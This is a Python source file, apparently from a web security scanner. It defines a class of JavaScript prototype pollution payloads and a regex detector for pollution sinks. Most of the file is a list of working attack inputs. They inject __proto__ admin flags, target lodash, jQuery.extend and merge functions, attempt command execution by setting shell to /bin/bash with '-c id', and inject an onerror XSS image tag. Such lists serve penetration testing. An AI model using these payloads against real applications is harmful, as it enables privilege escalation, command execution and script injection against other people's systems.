import re
from typing import Dict, List, Any


class PrototypePollutionExploits:
    """Server-side and Client-side Prototype Pollution exploits."""

    def generate_payloads(self) -> List[Dict]:
        return [
            {'name': 'Basic __proto__', 'payload': '{"__proto__":{"isAdmin":true}}', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
            {'name': 'Constructor prototype', 'payload': '{"constructor":{"prototype":{"isAdmin":true}}}', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
            {'name': 'Object.assign pollution', 'payload': 'Object.assign(target, JSON.parse(\'{"__proto__":{"polluted":true}}\'))', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
            {'name': 'jQuery.extend pollution', 'payload': '$.extend(true, {}, JSON.parse(\'{"__proto__":{"admin":true}}\'))', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
            {'name': 'lodash.defaultsDeep', 'payload': '_.defaultsDeep({}, JSON.parse(\'{"__proto__":{"role":"admin"}}\'))', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
            {'name': 'Merge deep pollution', 'payload': 'merge({}, {"__proto__": {"isAdmin": true}})', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
            {'name': 'RCE via prototype pollution', 'payload': '{"__proto__":{"shell":"/bin/bash","env":{"x":"-c id"}}}', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
            {'name': 'XSS via prototype pollution', 'payload': '{"__proto__":{"innerHTML":"<img src=x onerror=alert(1)>"}}', 'severity': 'HIGH', 'type': 'prototype_pollution'},
            {'name': 'Bypass via bracket notation', 'payload': 'data["__proto__"]["admin"] = true', 'severity': 'HIGH', 'type': 'prototype_pollution'},
            {'name': 'JSON.parse pollution', 'payload': 'JSON.parse(\'{"__proto__":{"polluted":"yes"}}\')', 'severity': 'CRITICAL', 'type': 'prototype_pollution'},
        ]

    def detect_indicators(self, body: str) -> List[Dict]:
        findings = []
        patterns = [
            (r'Object\.assign\s*\(', 'Object.assign — potential pollution sink'),
            (r'\$\.extend\s*\(', 'jQuery.extend — potential pollution sink'),
            (r'merge\s*\(', 'merge function — potential pollution sink'),
            (r'__proto__', '__proto__ reference — potential pollution vector'),
            (r'JSON\.parse.*__proto__', 'JSON.parse with __proto__ — active pollution'),
        ]
        for pattern, desc in patterns:
            if re.search(pattern, body, re.I):
                findings.append({'type': 'prototype_pollution', 'severity': 'HIGH', 'detail': desc, 'confidence': 0.7})
        return findings
